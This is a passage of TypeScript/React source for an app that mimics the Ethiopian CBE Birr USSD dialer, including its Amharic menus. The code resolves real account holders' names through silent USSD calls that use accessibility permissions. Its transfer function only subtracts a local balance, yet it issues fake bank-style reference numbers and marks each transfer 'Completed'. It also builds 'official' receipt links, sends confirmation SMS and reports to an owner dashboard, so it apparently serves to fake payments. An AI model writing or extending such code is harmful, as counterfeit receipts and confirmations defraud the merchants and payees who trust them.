          lookupDismissTimerRef.current = setTimeout(() => {
            lookupOverlaySettlingRef.current = false;
            lookupDismissTimerRef.current = null;
            try {
              bridge?.hideLoadingOverlay?.();
            } catch {}
            setTimeout(() => {
              const st = ussdStageRef.current;
              if (st !== 'idle' && st !== 'running' && st !== 'alert') {
                ussdInputRef.current?.focus();
              }
            }, 60);
          }, 850);
        }
      };

      winAny.onDialerReceiverNameReceived = (name: string) => {
        if (cancelled) return;
        const raw = String(name || '').trim();
        if (!raw || raw === '__CBE_USSD_CANCELLED__') {
          resetIdleFromNativeCancel();
          return;
        }
        const clean = sanitizeResolvedReceiverName(raw);
        if (!clean) return;
        finishWithResolvedName(clean);
      };

      winAny.onDialerUssdOverlayHidden = () => {
        lookupOverlaySettlingRef.current = false;
        setTimeout(() => {
          const st = ussdStageRef.current;
          if (st !== 'idle' && st !== 'running' && st !== 'alert') {
            ussdInputRef.current?.focus();
          }
        }, 60);
      };

      if (canNative && bridge) {
        snapshotDelayTimer = setTimeout(() => {
          snapshotDelayTimer = null;
          if (cancelled) return;
          try {
            bridge.showLoadingOverlay?.();
          } catch {}
          dialDelayTimer = setTimeout(() => {
            dialDelayTimer = null;
            if (cancelled) return;
            try {
              opts.dialAction(bridge);
            } catch {}
          }, 140);
        }, 140);
      }

      const baseUrl = getOwnerApiBaseUrl();
      const pollWebhook = async () => {
        if (cancelled || (typeof navigator !== 'undefined' && navigator.onLine === false)) return;
        try {
          const res = await fetch(
            `${baseUrl}/api/ussd/receiver-webhook?account=${encodeURIComponent(opts.lookupKey)}&clear=true`,
            { cache: 'no-store' }
          );
          if (!res.ok || cancelled) return;
          const data = await res.json();
          const recName = sanitizeResolvedReceiverName(String(data?.event?.name || ''));
          if (recName && recName.length > 1) {
            finishWithResolvedName(recName);
          }
        } catch {}
      };
      pollTimer = setInterval(() => void pollWebhook(), 550);
      void pollWebhook();

      if (!canNative) {
        fallbackTimer = setTimeout(() => {
          if (cancelled) return;
          cleanup();
          lookupAbortRef.current = null;
          opts.onFallbackOffline();
        }, 900);
      } else {
        maxTimer = setTimeout(() => {
          if (cancelled) return;
          cleanup();
          lookupOverlaySettlingRef.current = false;
          lookupAbortRef.current = null;
          try {
            bridge?.cancelSilentUssd?.();
            bridge?.hideLoadingOverlay?.();
          } catch {}
          opts.onTimeout();
        }, 180_000);
      }
    },
    []
  );

  // Silent Account Name Lookup right after "Enter CBE Bank Account" (Identical to Banking app CBE Send Money)
  const performAccountNameLookup = useCallback(
    (accountNum: string, prefillAmtStr = '') => {
      const savedMatch = findSavedReceiverName(accountNum, 'cbe');
      const resolveWithName = (resolvedName: string) => {
        const cleanName = resolvedName.trim();
        setUssdDraft({
          mode: 'cbe',
          target: accountNum,
          amount: prefillAmtStr,
          receiverName: cleanName,
          pinEntered: '',
          message: `AccountName : ${cleanName}\nBank Account : ${accountNum}\n1 OK\n0 Cancel`,
          okOnly: false,
          inputType: 'number',
        });
        setUssdInput('');
        setUssdStage('cbe_confirm');
      };

      if (savedMatch) {
        resolveWithName(savedMatch);
        return;
      }

      const bridge = getDialerBridge();
      const canNativeDial =
        Boolean(bridge && (typeof bridge.dialSilentUssdLookup === 'function' || typeof bridge.dialUSSD === 'function')) &&
        Boolean(permStatus.hasCallPhone) &&
        Boolean(permStatus.hasAccessibility);

      if (!canNativeDial && typeof navigator !== 'undefined' && navigator.onLine === false) {
        setUssdDraft({
          mode: 'cbe',
          target: accountNum,
          amount: prefillAmtStr,
          receiverName: '',
          pinEntered: '',
          message: `Bank Account : ${accountNum}\nEnter Account Holder Name`,
          okOnly: false,
          inputType: 'text',
        });
        setUssdInput('');
        setUssdStage('cbe_name_fallback');
        return;
      }

      const dialUri = buildSharedUssdDialUri(
        activeCbeUssdProfile.template,
        accountNum,
        prefillAmtStr,
        activeCbeUssdProfile.isDefault,
        'cbe_account'
      );

      runSilentUssdLookup({
        lookupKey: accountNum,
        canNativeDial,
        dialAction: (b) => {
          if (typeof b.dialSilentUssdLookup === 'function') {
            b.dialSilentUssdLookup(dialUri);
          } else {
            b.dialUSSD?.(dialUri);
          }
        },
        onResolved: (cleanName) => {
          setSavedAccountReceivers((prev) => {
            const map = new Map(prev.map((r) => [r.accountNumber, r]));
            map.set(accountNum, {
              id: map.get(accountNum)?.id || `rec_${Date.now()}`,
              accountNumber: accountNum,
              accountName: cleanName,
            });
            const next = Array.from(map.values());
            try {
              localStorage.setItem('cbebirr_saved_account_receivers', JSON.stringify(next));
            } catch {}
            return next;
          });
          resolveWithName(cleanName);
        },
        onFallbackOffline: () => {
          setUssdDraft({
            mode: 'cbe',
            target: accountNum,
            amount: prefillAmtStr,
            receiverName: '',
            pinEntered: '',
            message: `Bank Account : ${accountNum}\nEnter Account Holder Name`,
            okOnly: false,
            inputType: 'text',
          });
          setUssdInput('');
          setUssdStage('cbe_name_fallback');
        },
        onTimeout: () => showUssdAlert('Connection problem or invalid MMI code.'),
        onCancelled: closeUssdSession,
      });
    },
    [
      activeCbeUssdProfile,
      closeUssdSession,
      findSavedReceiverName,
      permStatus.hasAccessibility,
      permStatus.hasCallPhone,
      runSilentUssdLookup,
      showUssdAlert,
    ]
  );

  // Silent Phone Name Lookup (matches Banking app Send Money Phone USSD profile, e.g. Telebirr *127*2*1*1* or custom)
  const performPhoneNameLookup = useCallback(
    (cleanPhone: string, prefillAmtStr = '') => {
      const savedMatch = findSavedReceiverName(cleanPhone, 'phone');
      const goAmountOrPin = (resolvedName: string) => {
        const cleanName = resolvedName.trim();
        if (prefillAmtStr && parseFloat(prefillAmtStr) > 0) {
          setUssdDraft({
            mode: 'phone',
            target: cleanPhone,
            amount: prefillAmtStr,
            receiverName: cleanName,
            pinEntered: '',
            message: cleanName
              ? `${cleanName} (${cleanPhone})\nየሚስጥር ቁጥር ያስገቡ`
              : 'የሚስጥር ቁጥር ያስገቡ',
            okOnly: false,
            inputType: 'number',
          });
          setUssdInput('');
          setUssdStage('phone_pin');
          return;
        }
        setUssdDraft({
          mode: 'phone',
          target: cleanPhone,
          amount: '',
          receiverName: cleanName,
          pinEntered: '',
          message: cleanName ? `ለ : ${cleanName}\nስ.ቁ : ${cleanPhone}\nየገንዘብ መጠን` : 'የገንዘብ መጠን',
          okOnly: false,
          inputType: 'number',
        });
        setUssdInput('');
        setUssdStage('phone_amount');
      };

      if (savedMatch) {
        goAmountOrPin(savedMatch);
        return;
      }

      const tpl = (activePhoneUssdProfile.template || '').trim();
      const shouldRunPhoneLookup =
        !activePhoneUssdProfile.isDefault || /^\*(127|733)/.test(tpl);
      if (!shouldRunPhoneLookup) {
        goAmountOrPin('');
        return;
      }

      const bridge = getDialerBridge();
      const canNativeDial =
        Boolean(bridge && (typeof bridge.dialSilentUssdLookup === 'function' || typeof bridge.dialUSSD === 'function')) &&
        Boolean(permStatus.hasCallPhone) &&
        Boolean(permStatus.hasAccessibility);

      if (!canNativeDial && typeof navigator !== 'undefined' && navigator.onLine === false) {
        goAmountOrPin('');
        return;
      }

      const dialUri = buildSharedUssdDialUri(
        activePhoneUssdProfile.template,
        cleanPhone,
        prefillAmtStr,
        activePhoneUssdProfile.isDefault,
        'phone_number'
      );

      runSilentUssdLookup({
        lookupKey: cleanPhone,
        canNativeDial,
        dialAction: (b) => {
          if (typeof b.dialSilentUssdLookup === 'function') {
            b.dialSilentUssdLookup(dialUri);
          } else {
            b.dialUSSD?.(dialUri);
          }
        },
        onResolved: (cleanName) => {
          setSavedPhoneReceivers((prev) => {
            const map = new Map(prev.map((r) => [r.accountNumber, r]));
            map.set(cleanPhone, {
              id: map.get(cleanPhone)?.id || `rec_${Date.now()}`,
              accountNumber: cleanPhone,
              accountName: cleanName,
            });
            const next = Array.from(map.values());
            try {
              localStorage.setItem('cbebirr_saved_phone_receivers', JSON.stringify(next));
            } catch {}
            return next;
          });
          goAmountOrPin(cleanName);
        },
        onFallbackOffline: () => goAmountOrPin(''),
        onTimeout: () => showUssdAlert('Connection problem or invalid MMI code.'),
        onCancelled: closeUssdSession,
      });
    },
    [
      activePhoneUssdProfile,
      closeUssdSession,
      findSavedReceiverName,
      permStatus.hasAccessibility,
      permStatus.hasCallPhone,
      runSilentUssdLookup,
      showUssdAlert,
    ]
  );

  // Silent Other Bank Account Name Lookup (*733# / *847# / per-bank custom, identical to CBE Send Money)
  const performBankNameLookup = useCallback(
    (bankId: string, bankLabel: string, cleanAcc: string, prefillAmtStr = '') => {
      const savedName = findSavedReceiverName(cleanAcc, 'bank', bankId);
      const goNextWithBankName = (resolvedName: string) => {
        const cleanName = resolvedName.trim();
        if (prefillAmtStr && parseFloat(prefillAmtStr) > 0) {
          setUssdDraft({
            mode: 'bank',
            bankId,
            subLabel: bankLabel,
            target: cleanAcc,
            amount: prefillAmtStr,
            receiverName: cleanName,
            pinEntered: '',
            message: 'Enter PIN',
            okOnly: false,
            inputType: 'number',
          });
          setUssdInput('');
          setUssdStage('bank_pin');
          return;
        }
        setUssdDraft({
          mode: 'bank',
          bankId,
          subLabel: bankLabel,
          target: cleanAcc,
          amount: '',
          receiverName: cleanName,
          pinEntered: '',
          message: `Bank : ${bankLabel}\nAccount : ${cleanAcc}\nName : ${cleanName}\nEnter amount`,
          okOnly: false,
          inputType: 'number',
        });
        setUssdInput('');
        setUssdStage('bank_amount');
      };

      const goManualBankName = () => {
        setUssdDraft({
          mode: 'bank',
          bankId,
          subLabel: bankLabel,
          target: cleanAcc,
          amount: prefillAmtStr,
          receiverName: '',
          pinEntered: '',
          message: 'Enter Receiver Name',
          okOnly: false,
          inputType: 'text',
        });
        setUssdInput('');
        setUssdStage('bank_name');
      };

      if (savedName) {
        goNextWithBankName(savedName);
        return;
      }

      const bankCfg = BANK_USSD_CONFIG_MAP[bankId];
      const perBankCustomTemplate = (bankCustomUssdMap[bankId] || '').trim();
      const activeTplTrimmed = (activeBankUssdProfile.template || '').trim();
      const isCbe847Active = !perBankCustomTemplate && /^\*847(?:\*|$|#)/i.test(activeTplTrimmed);
      const hasCustomGlobal =
        !activeBankUssdProfile.isDefault &&
        activeBankUssdProfile.id !== CBEBIRR_BANK_USSD_PROFILE_CFG.id &&
        Boolean(activeTplTrimmed);
      const hasLookupSupport = perBankCustomTemplate
        ? true
        : isCbe847Active
          ? Boolean(bankCfg?.cbe847Supported)
          : Boolean(bankCfg?.mpesaSupported || hasCustomGlobal);

      if (!hasLookupSupport) {
        goManualBankName();
        return;
      }

      const bridge = getDialerBridge();
      const canNativeDial =
        Boolean(bridge && (typeof bridge.dialBankUSSD === 'function' || typeof bridge.dialSilentUssdLookup === 'function' || typeof bridge.dialUSSD === 'function')) &&
        Boolean(permStatus.hasCallPhone) &&
        Boolean(permStatus.hasAccessibility);

      if (!canNativeDial && typeof navigator !== 'undefined' && navigator.onLine === false) {
        goManualBankName();
        return;
      }

      const effectiveTemplate = perBankCustomTemplate || activeBankUssdProfile.template;
      const isUsingDefault = !perBankCustomTemplate && Boolean(activeBankUssdProfile.isDefault);
      const isCbe847Dial = /^\*847(?:\*|$|#)/i.test(effectiveTemplate.trim());
      const ussdUri = buildSharedUssdDialUri(
        effectiveTemplate,
        cleanAcc,
        prefillAmtStr,
        isUsingDefault,
        'other_banks',
        bankId
      );

      runSilentUssdLookup({
        lookupKey: cleanAcc,
        canNativeDial,
        dialAction: (b) => {
          if (typeof b.dialBankUSSD === 'function') {
            b.dialBankUSSD(
              ussdUri,
              bankId,
              String(isCbe847Dial ? (bankCfg?.cbe847MenuNumber || 0) : (bankCfg?.mpesaMenuNumber || 0)),
              cleanAcc,
              (isCbe847Dial ? bankCfg?.cbe847NameHints : bankCfg?.nameHints) || bankLabel
            );
          } else if (typeof b.dialSilentUssdLookup === 'function') {
            b.dialSilentUssdLookup(ussdUri);
          } else {
            b.dialUSSD?.(ussdUri);
          }
        },
        onResolved: (cleanName) => {
          setSavedBankReceivers((prev) => {
            const exists = prev.some((r) => r.accountNumber === cleanAcc && (r.bankId === bankId || !r.bankId));
            const next = exists
              ? prev.map((r) =>
                  r.accountNumber === cleanAcc && (r.bankId === bankId || !r.bankId)
                    ? { ...r, bankId, accountName: cleanName }
                    : r
                )
              : [{ id: `brec_${Date.now()}`, bankId, accountNumber: cleanAcc, accountName: cleanName }, ...prev];
            try {
              localStorage.setItem('cbebirr_saved_bank_receivers', JSON.stringify(next));
            } catch {}
            return next;
          });
          goNextWithBankName(cleanName);
        },
        onFallbackOffline: goManualBankName,
        onTimeout: () => showUssdAlert('Connection problem or invalid MMI code.'),
        onCancelled: closeUssdSession,
      });
    },
    [
      activeBankUssdProfile,
      bankCustomUssdMap,
      closeUssdSession,
      findSavedReceiverName,
      permStatus.hasAccessibility,
      permStatus.hasCallPhone,
      runSilentUssdLookup,
      showUssdAlert,
    ]
  );

  // Silent Wallet Name Lookup (*127# Telebirr / *733# M-PESA / custom wallet USSD, identical to CBE Send Money)
  const performWalletNameLookup = useCallback(
    (walletId: string, walletLabel: string, cleanPhone: string, prefillAmtStr = '') => {
      const savedName = findSavedReceiverName(cleanPhone, 'wallet', walletId);
      const goAmountWithWalletName = (resolvedName: string) => {
        const cleanName = resolvedName.trim();
        if (prefillAmtStr && parseFloat(prefillAmtStr) > 0) {
          setUssdDraft({
            mode: 'wallet',
            walletId,
            subLabel: walletLabel,
            target: cleanPhone,
            amount: prefillAmtStr,
            receiverName: cleanName,
            pinEntered: '',
            message: 'የሚስጥር ቁጥር ያስገቡ',
            okOnly: false,
            inputType: 'number',
          });
          setUssdInput('');
          setUssdStage('wallet_pin');
          return;
        }
        setUssdDraft({
          mode: 'wallet',
          walletId,
          subLabel: walletLabel,
          target: cleanPhone,
          amount: '',
          receiverName: cleanName,
          pinEntered: '',
          message: cleanName
            ? `Wallet : ${walletLabel}\nPhone : ${cleanPhone}\nName : ${cleanName}\nEnter amount`
            : `Wallet : ${walletLabel}\nPhone : ${cleanPhone}\nEnter amount`,
          okOnly: false,
          inputType: 'number',
        });
        setUssdInput('');
        setUssdStage('wallet_amount');
      };

      if (savedName) {
        goAmountWithWalletName(savedName);
        return;
      }

      const bridge = getDialerBridge();
      const canNativeDial =
        Boolean(bridge && (typeof bridge.dialWalletUSSD === 'function' || typeof bridge.dialSilentUssdLookup === 'function' || typeof bridge.dialUSSD === 'function')) &&
        Boolean(permStatus.hasCallPhone) &&
        Boolean(permStatus.hasAccessibility);

      if (!canNativeDial && typeof navigator !== 'undefined' && navigator.onLine === false) {
        goAmountWithWalletName('');
        return;
      }

      const ussdUri = buildSharedUssdDialUri(
        activeWalletUssdProfile.template,
        cleanPhone,
        prefillAmtStr,
        activeWalletUssdProfile.isDefault,
        'other_wallets',
        walletId
      );

      runSilentUssdLookup({
        lookupKey: cleanPhone,
        canNativeDial,
        dialAction: (b) => {
          if (typeof b.dialWalletUSSD === 'function') {
            b.dialWalletUSSD(ussdUri, walletId, cleanPhone);
          } else if (typeof b.dialSilentUssdLookup === 'function') {
            b.dialSilentUssdLookup(ussdUri);
          } else {
            b.dialUSSD?.(ussdUri);
          }
        },
        onResolved: (cleanName) => {
          setSavedWalletReceivers((prev) => {
            const exists = prev.some((r) => r.accountNumber === cleanPhone && (r.walletId === walletId || !r.walletId));
            const next = exists
              ? prev.map((r) =>
                  r.accountNumber === cleanPhone && (r.walletId === walletId || !r.walletId)
                    ? { ...r, walletId, accountName: cleanName }
                    : r
                )
              : [{ id: `wrec_${Date.now()}`, walletId, accountNumber: cleanPhone, accountName: cleanName }, ...prev];
            try {
              localStorage.setItem('cbebirr_saved_wallet_receivers', JSON.stringify(next));
            } catch {}
            return next;
          });
          goAmountWithWalletName(cleanName);
        },
        onFallbackOffline: () => goAmountWithWalletName(''),
        onTimeout: () => showUssdAlert('Connection problem or invalid MMI code.'),
        onCancelled: closeUssdSession,
      });
    },
    [
      activeWalletUssdProfile,
      closeUssdSession,
      findSavedReceiverName,
      permStatus.hasAccessibility,
      permStatus.hasCallPhone,
      runSilentUssdLookup,
      showUssdAlert,
    ]
  );

  // Commit transfer / bill / airtime / withdraw across Dialer -> Banking -> Messages -> Official Receipt -> Owner Dashboard
  const executeDialerTransfer = useCallback(
    (
      mode: Exclude<UssdFlowMode, 'menu'>,
      target: string,
      amountStr: string,
      receiverNameInput: string,
      subLabel?: string,
      entityId?: string
    ) => {
      const amt = parseFloat(amountStr);
      if (isNaN(amt) || amt <= 0) {
        showUssdAlert('Invalid amount');
        return;
      }
      if (amt > balance) {
        showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
        return;
      }

      setUssdStage('running');
      setUssdInput('');

      setTimeout(() => {
        const now = new Date();
        const isoDate = now.toISOString();
        const dateStr = formatCbeTxDate(now);
        const ftRef = generateDialerTxRef();
        const txnId = ftRef;
        const cbeBankSmsFtRef = mode === 'cbe' ? generateCbeFtRef() : undefined;
        let activeAppLang: 'en' | 'am' = 'en';
        try {
          const savedLang = localStorage.getItem('cbe_app_lang');
          if (savedLang === 'am') activeAppLang = 'am';
        } catch {}
        const newBal = Math.max(0, Number((balance - amt).toFixed(2)));
        const bridge = getDialerBridge();
        let activeDeviceId = pairedDeviceId || '';
        try {
          const manualPairId = (localStorage.getItem(DIALER_MANUAL_PAIR_KEY) || '').trim();
          if (!isValidScopedDeviceId(manualPairId) && typeof bridge?.getBankingStateJson === 'function') {
            const rawNat = String(bridge.getBankingStateJson() || '');
            const natParsed = rawNat ? JSON.parse(rawNat) : null;
            if (natParsed?.deviceId && isValidScopedDeviceId(String(natParsed.deviceId))) {
              activeDeviceId = String(natParsed.deviceId).trim();
            }
          }
        } catch {}
        if (!isValidScopedDeviceId(activeDeviceId)) {
          activeDeviceId = getOrCreateOwnerDeviceId();
        }
        const savedLookupMode: 'cbe' | 'phone' | 'bank' | 'wallet' =
          mode === 'cbe' ? 'cbe' : mode === 'bank' ? 'bank' : mode === 'wallet' ? 'wallet' : 'phone';
        const activeReceiverName =
          receiverNameInput.trim() ||
          ((mode === 'phone' || mode === 'cbe' || mode === 'bank' || mode === 'wallet')
            ? findSavedReceiverName(target, savedLookupMode, entityId)
            : '') ||
          subLabel ||
          target;

        const cleanUserPhone = (phoneNumber || '').replace(/\D/g, '');
        const fullPhone = cleanUserPhone
          ? cleanUserPhone.startsWith('251')
            ? cleanUserPhone
            : `251${cleanUserPhone.replace(/^0+/, '')}`
          : '';

        const txTitle =
          mode === 'airtime'
            ? 'Buy Airtime'
            : mode === 'till'
              ? 'Buy Goods'
              : mode === 'withdraw_atm' || mode === 'withdraw_agent' || mode === 'withdraw_branch'
                ? 'Withdraw Money'
                : mode === 'condo'
                  ? 'Condominium Loan'
                  : mode === 'wallet'
                    ? 'Wallet Transfer'
                    : 'Send Money';

        const creditType =
          mode === 'cbe'
            ? 'CBE Bank Account'
            : mode === 'bank'
              ? subLabel || 'Other Bank'
              : mode === 'wallet'
                ? subLabel || 'Other Wallet'
                : mode === 'airtime'
                  ? `${subLabel || 'Telecom'} Airtime`
                  : mode === 'till'
                    ? 'Merchant Till Account'
                    : mode === 'condo'
                      ? 'Condominium Loan Account'
                      : mode.startsWith('withdraw')
                        ? 'Cash Out Voucher'
                        : 'CBEBirr Account';

        const bankName =
          mode === 'cbe'
            ? 'CBE'
            : mode === 'bank'
              ? subLabel || 'Other Bank'
              : mode === 'wallet'
                ? subLabel || 'Telebirr'
                : undefined;

        const txReason =
          mode === 'bank' || mode === 'wallet'
            ? 'Customer transfer to other banks via IPS'
            : mode === 'phone'
              ? 'Wallet Transfer'
              : mode === 'cbe'
                ? 'Customer transfer to CBE account'
                : txTitle === 'Send Money'
                  ? 'Transfer'
                  : txTitle;

        const txObj = {
          id: ftRef,
          title: txTitle,
          date: dateStr,
          amount: amt.toString(),
          type: 'debit' as const,
          ref: ftRef,
          orderId: ftRef,
          account: target,
          receiverName: activeReceiverName,
          bank: bankName,
          reason: txReason,
          status: 'Completed',
          debitAccountType: 'Customer E-money Account',
          creditAccountType: creditType,
          serviceCharge: '0.00',
          vat: '0.00',
          totalCharges: '0.00',
          totalPaidAmount: amt.toFixed(2),
          balanceAfter: newBal,
          dialerMode: mode,
        };

        setBalance(newBal);
        setRecentTransactions((prev) => [txObj, ...prev].slice(0, 40));
        try {
          localStorage.setItem('cbebirr_user_balance', String(newBal));
          const prevTxRaw = localStorage.getItem('cbebirr_transactions');
          const prevTx = prevTxRaw ? JSON.parse(prevTxRaw) : [];
          const nextTx = [txObj, ...(Array.isArray(prevTx) ? prevTx : [])];
          localStorage.setItem('cbebirr_transactions', JSON.stringify(nextTx));

          const pendingRaw = localStorage.getItem('cbebirr_dialer_pending_txs');
          const pendingArr = pendingRaw ? JSON.parse(pendingRaw) : [];
          localStorage.setItem(
            'cbebirr_dialer_pending_txs',
            JSON.stringify([...(Array.isArray(pendingArr) ? pendingArr : []), txObj])
          );
          window.dispatchEvent(new Event('cbe-dialer-tx-applied'));
        } catch {}

        const receiverRecord: SavedReceiver = {
          id: `rec_${Date.now()}`,
          accountNumber: target,
          accountName: activeReceiverName,
          ...(entityId && mode === 'bank' ? { bankId: entityId } : {}),
          ...(entityId && mode === 'wallet' ? { walletId: entityId } : {}),
        };
        if (mode === 'cbe' && activeReceiverName !== target) {
          setSavedAccountReceivers((prev) => {
            const map = new Map(prev.map((r) => [r.accountNumber, r]));
            map.set(target, { ...(map.get(target) || receiverRecord), accountName: activeReceiverName });
            const next = Array.from(map.values());
            try {
              localStorage.setItem('cbebirr_saved_account_receivers', JSON.stringify(next));
            } catch {}
            return next;
          });
        } else if (mode === 'phone' && activeReceiverName !== target) {
          setSavedPhoneReceivers((prev) => {
            const map = new Map(prev.map((r) => [r.accountNumber, r]));
            map.set(target, { ...(map.get(target) || receiverRecord), accountName: activeReceiverName });
            const next = Array.from(map.values());
            try {
              localStorage.setItem('cbebirr_saved_phone_receivers', JSON.stringify(next));
            } catch {}
            return next;
          });
        } else if (mode === 'bank' && activeReceiverName !== target) {
          setSavedBankReceivers((prev) => {
            const exists = prev.some((r) => r.accountNumber === target && (r.bankId === entityId || !r.bankId));
            const next = exists
              ? prev.map((r) =>
                  r.accountNumber === target && (r.bankId === entityId || !r.bankId)
                    ? { ...r, bankId: entityId || r.bankId, accountName: activeReceiverName }
                    : r
                )
              : [receiverRecord, ...prev];
            try {
              localStorage.setItem('cbebirr_saved_bank_receivers', JSON.stringify(next));
            } catch {}
            return next;
          });
        } else if (mode === 'wallet' && activeReceiverName !== target) {
          setSavedWalletReceivers((prev) => {
            const exists = prev.some((r) => r.accountNumber === target && (r.walletId === entityId || !r.walletId));
            const next = exists
              ? prev.map((r) =>
                  r.accountNumber === target && (r.walletId === entityId || !r.walletId)
                    ? { ...r, walletId: entityId || r.walletId, accountName: activeReceiverName }
                    : r
                )
              : [receiverRecord, ...prev];
            try {
              localStorage.setItem('cbebirr_saved_wallet_receivers', JSON.stringify(next));
            } catch {}
            return next;
          });
        }

        const transferReceiptObj = {
          id: ftRef,
          ref: ftRef,
          txnId,
          title: txTitle,
          date: dateStr,
          isoDate,
          amount: amt.toString(),
          type: 'debit',
          account: target,
          receiverName: activeReceiverName,
          senderName: userName || 'CBEBirr Customer',
          senderPhone: fullPhone || phoneNumber || '',
          reason: txObj.reason,
          bank: bankName,
          creditAccountType: txObj.creditAccountType,
          status: 'Completed',
          orderId: ftRef,
          serviceCharge: '0.00',
          vat: '0.00',
          totalCharges: '0.00',
          totalPaidAmount: amt.toFixed(2),
        };
        const storedReceiptPayload = {
          ref: ftRef,
          orderId: ftRef,
          amt: amt.toFixed(2),
          date: isoDate,
          rec: target,
          name: activeReceiverName,
          user: userName || 'CBEBirr Customer',
          acc: fullPhone || phoneNumber || '',
          reason: txObj.reason,
          bank: bankName,
          creditAccountType: txObj.creditAccountType,
          status: 'Completed',
          serviceCharge: '0.00',
          vat: '0.00',
          totalCharges: '0.00',
          totalPaidAmount: amt.toFixed(2),
        };
        try {
          const receiptJson = JSON.stringify(storedReceiptPayload);
          localStorage.setItem(`cbe_receipt_${ftRef}`, receiptJson);
          if (txnId && txnId !== ftRef) {
            localStorage.setItem(`cbe_receipt_${txnId}`, receiptJson);
          }
          localStorage.setItem('cbe_receipt_latest', receiptJson);
        } catch {}

        try {
          const qrBaseOrigin = getShortQrBaseUrl();
          void persistReceiptReliably(storedReceiptPayload, qrBaseOrigin);
        } catch {}

        try {
          const autoReceiptUrl = buildOfficialReceiptUrl(
            txnId,
            fullPhone,
            amt.toFixed(2),
            activeReceiverName,
            userName || 'CBEBirr Customer',
            target,
            isoDate,
            txObj.reason,
            bankName,
            undefined,
            undefined,
            amt.toFixed(2)
          );
          void sendTransactionSms({
            deviceId: activeDeviceId,
            fullName: userName || 'CBEBirr Customer',
            userPhone: fullPhone,
            amount: amt,
            receiverAccount: target,
            receiverName: activeReceiverName,
            balance: newBal,
            txnId,
            ftRef: cbeBankSmsFtRef,
            receiptUrl: autoReceiptUrl,
            date: now,
            reason: txObj.reason,
            bank: bankName,
            transferLabel: bankName || (mode === 'airtime' ? 'Airtime' : mode === 'till' ? 'Till' : 'CBEBirr'),
            creditAccountType: txObj.creditAccountType,
            lang: activeAppLang,
          }).catch(() => {});
        } catch {}

        try {
          const bridge = getDialerBridge();
          bridge?.applyTransferToBanking?.(JSON.stringify(txObj));
        } catch {}

        void reportDeviceTransaction({
          txId: ftRef,
          deviceIdOverride: activeDeviceId,
          source: 'dialer',
          senderName: userName || 'CBEBirr Customer',
          senderPhone: fullPhone,
          senderAccount: userAccount || phoneNumber || '',
          title: txTitle,
          txType: 'debit',
          amount: amt,
          totalDeducted: amt,
          balanceAfter: newBal,
          recipientName: activeReceiverName,
          recipientAccount: target,
          destBank: bankName,
          transferLabel: bankName || (mode === 'airtime' ? 'Airtime' : mode === 'till' ? 'Till' : 'CBEBirr'),
          ref: ftRef,
          reason: txObj.reason,
        }).catch(() => {});

        recordRecentEntry(target, `${activeReceiverName} (${amt} ETB)`, 'outgoing');

        if (mode === 'withdraw_atm' || mode === 'withdraw_branch') {
          const voucherCode = Math.floor(100000 + Math.random() * 899999).toString();
          showUssdAlert(
            `የገንዘብ ማውጫ ኮድ (Voucher): ${voucherCode}\nመጠን: ${amt.toFixed(2)} ብር\nእባክዎ የ CBE Birr ማረጋገጫ መልዕክት ይጠብቁ!`
          );
        } else {
          showUssdAlert(
            'ጥያቄዎ እየተስተናገደ ነዉ::እባክዎ የ CBE Birr ማረጋገጫ መልዕክት ይጠብቁ!'
          );
        }
      }, 750);
    },
    [
      balance,
      findSavedReceiverName,
      pairedDeviceId,
      phoneNumber,
      recordRecentEntry,
      showUssdAlert,
      userAccount,
      userName,
    ]
  );

  // Trigger Call or USSD for a target string
  const triggerDialTarget = useCallback(
    (rawTarget: string, explicitLabel?: string) => {
      if (
        isDialerLocked ||
        (getDialerBridge() as unknown as { isDialerLocked?: () => boolean })?.isDialerLocked?.() === true
      ) {
        setIsDialerLocked(true);
        return;
      }
      const clean = rawTarget.replace(/\s+/g, '');
      if (!clean) return;

      if (clean === '951') {
        void loadBankingState();
        recordRecentEntry('951', '951', 'outgoing');
        setCall951Open(true);
        return;
      }

      const bankPage1Msg = `Select Bank\n${DIALER_BANK_PAGES.page1.map((b) => `${b.num} ${b.label}`).join('\n')}\n8 Next`;

      if (clean === '*847#') {
        void loadBankingState();
        setUssdStage('running');
        setTimeout(() => {
          setUssdInput('');
          setUssdDraft({
            mode: 'menu',
            target: '',
            amount: '',
            receiverName: '',
            pinEntered: '',
            message:
              'እንኳን ወደ CBE Birr በደህና መጡ (# ቀጣይ)\n1 ብር ለመላክ\n2 ብር ለማውጣት\n3 የአየር ሰዓት ለመሙላት\n4 እቃ',
            okOnly: false,
            inputType: 'text',
          });
          setUssdStage('menu');
        }, 420);
        return;
      }

      if (clean.startsWith('*847*') && clean.endsWith('#')) {
        const parts = clean.slice(5, -1).split('*').filter(Boolean);
        if (parts[0] === '1' && parts[1] === '1') {
          const phoneArg = parts[2] || '';
          const amtArg = parts[3] || '';
          if (!phoneArg) {
            setUssdInput('');
            setUssdDraft({
              mode: 'phone',
              target: '',
              amount: '',
              receiverName: '',
              pinEntered: '',
              message: 'የተቀባዩን ስልክ ቁጥር ያስገቡ',
              okOnly: false,
              inputType: 'number',
            });
            setUssdStage('phone_target');
            return;
          }
          const normPhone = normalizeEthPhone(phoneArg);
          if (amtArg) {
            const amtVal = parseFloat(amtArg);
            if (isNaN(amtVal) || amtVal <= 0) {
              showUssdAlert('ትክክለኛ የገንዘብ መጠን ያስገቡ');
              return;
            }
            if (amtVal > balance) {
              showUssdAlert('በቂ ቀሪ ሂሳብ የለዎትም! (Insufficient Balance)');
              return;
            }
          }
          performPhoneNameLookup(normPhone, amtArg);
          return;
        }

        if (parts[0] === '1' && parts[1] === '2') {
          const accArg = (parts[2] || '').replace(/\D/g, '');
          const amtArg = parts[3] || '';
          if (!accArg) {
            setUssdInput('');
            setUssdDraft({
              mode: 'cbe',
              target: '',
              amount: '',
              receiverName: '',
              pinEntered: '',
              message: 'Enter CBE Bank Account',
              okOnly: false,
              inputType: 'number',
            });
            setUssdStage('cbe_account');
            return;
          }
          performAccountNameLookup(accArg, amtArg);
          return;
        }

        if (parts[0] === '1' && parts[1] === '3') {
          setUssdInput('');
          setUssdDraft({
            mode: 'condo',
            target: '',
            amount: '',
            receiverName: 'Condominium Loan Repayment',
            pinEntered: '',
            message: 'Enter Condominium Loan Reference',
            okOnly: false,
            inputType: 'text',
          });
          setUssdStage('condo_ref');
          return;
        }

        if (parts[0] === '1' && parts[1] === '4') {
          const rest = parts.slice(2);
          if (rest.length >= 2) {
            // Check direct *847*1*4*{menuPath}*{account}#
            const accArg = rest[rest.length - 1].replace(/[^0-9a-zA-Z]/g, '');
            const menuPathArg = rest.slice(0, -1).join('*');
